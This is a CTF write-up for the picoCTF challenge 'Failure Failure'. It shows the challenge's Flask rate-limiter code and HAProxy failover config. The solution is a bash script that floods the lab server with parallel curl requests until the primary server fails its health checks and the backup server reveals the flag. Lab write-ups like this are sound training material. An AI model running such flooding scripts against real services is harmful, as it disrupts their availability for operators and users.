# Failure Failure #

## Overview ##

Difficulty: Medium

Category: [General Skills](../)

Tags: `#generalskills #loadbalancing #proxy`

## Description ##

Welcome to Failure Failure — a high-available system.

This challenge simulates a real-world failover scenario where one server is prioritized over the other.

A load balancer stands between you and the truth — and it won't hand over the flag until you force its hand.

You can begin your journey here
to try and retrieve the flag.

For reference:

- The HAProxy configuration used in this challenge is available here.
- The application code is available here.

Download the message.

## Approach ##

Inspecting the provided `app.py` we see the `/` endpoint handled by the `home()` function, has a rate limiter configured for a maximum of 300 requests per minute. When this limit is exceeded the `ratelimit_exceeded()` error handler is called which in turn responds to the request with `"Service Unavailable: Rate limit exceeded"` and a HTTP status code of `503` (`Service Unavailable`).

`home()` checks if the primary server or backup server is handling this request via a `IS_BACKUP` environment variable. If the backup server is handling the request we have successfully overloaded the primary server and the flag is dropped in the response as a result.

    from flask import Flask, render_template
    from dotenv import load_dotenv
    from flask_limiter import Limiter
    import os
    
    load_dotenv()
    
    app = Flask(__name__)
    
    # Custom key function for global rate limiting
    def global_rate_limit_key():
        return "global"
    
    # Initialize rate limiter with global key function
    limiter = Limiter(
        key_func=global_rate_limit_key,
        app=app,
        default_limits=["300 per minute"]
    )
    
    # Custom error handler for rate limit exceeded
    @app.errorhandler(429)
    def ratelimit_exceeded(e):
        return "Service Unavailable: Rate limit exceeded", 503
    
    @app.route('/')
    @limiter.limit("300 per minute")
    def home():
        print("value:", os.getenv("IS_BACKUP"))
        if os.getenv("IS_BACKUP") == "yes":
            flag = os.getenv("FLAG")
        else:
            flag = "No flag in this service"
        return render_template("index.html", flag=flag)

Inspecting the [HAProxy](https://www.haproxy.org) configuration we see that the load balancer switches to the backup server when it's responses are not the expected HTTP `200` status code for `fall` number of checks, which are performed at the `inter` rate. Therefore if we can hit the configured rate limiter of the primary server (> 300 requests per minute) and start generating `503` status codes we can trigger this condition.

    backend servers
        option httpchk GET /
        http-check expect status 200
        server s1 *:8000 check inter 2s fall 2 rise 3
        server s2 *:9000 check backup inter 2s fall 2 rise 3

## Solution ##

A quick and dirty solution was to create a bash shell script that used `curl` to send the request to the server and parse the response text using `grep` for the flag prefix `academy`. Running this in a loop and spawning multiple background jobs running this loop we can reach the > 300 requests per minute threshold.

The final script used :

    #!/usr/bin/env bash
    
    worker() {
      while true; do
        # send request to the server and parse response text for flag
        curl -sS $server | grep academy
        if [ $? -eq 0 ]; then
          echo "flag dropped!"
          break;
        fi
      done
    }

    # challenge server address required as an argument
    if [ $# -lt 1 ]; then
        echo "Usage: $0 <server>"
        exit 1
    fi

    server="$1"

    # spawn 4 parallel background processes
    worker "A" &
    worker "B" &
    worker "C" &
    worker "D" &

    # wait for all background jobs to complete
    wait

Output from running the script against the challenge server :

    $ ./pwn-ff.sh http://xebec.cylabacademy.net:11732/
    <p>academy{...........redacted.............}</p>
    <p>academy{...........redacted.............}</p>
    <p>academy{...........redacted.............}</p>
    <p>academy{...........redacted.............}</p>
    flag dropped!
    flag dropped!
    flag dropped!
    flag dropped!

As the four background processed trigger the condition they each get the response from the background server as the load balancer switches over.

Where the actual flag value has been redacted for the purposes of this write up.

(Having missed the picoCTF-2026 event, I'm still slowly working my way through the challenges in my own time - by this time picoCTF has moved its new CyLab Security Academy home)
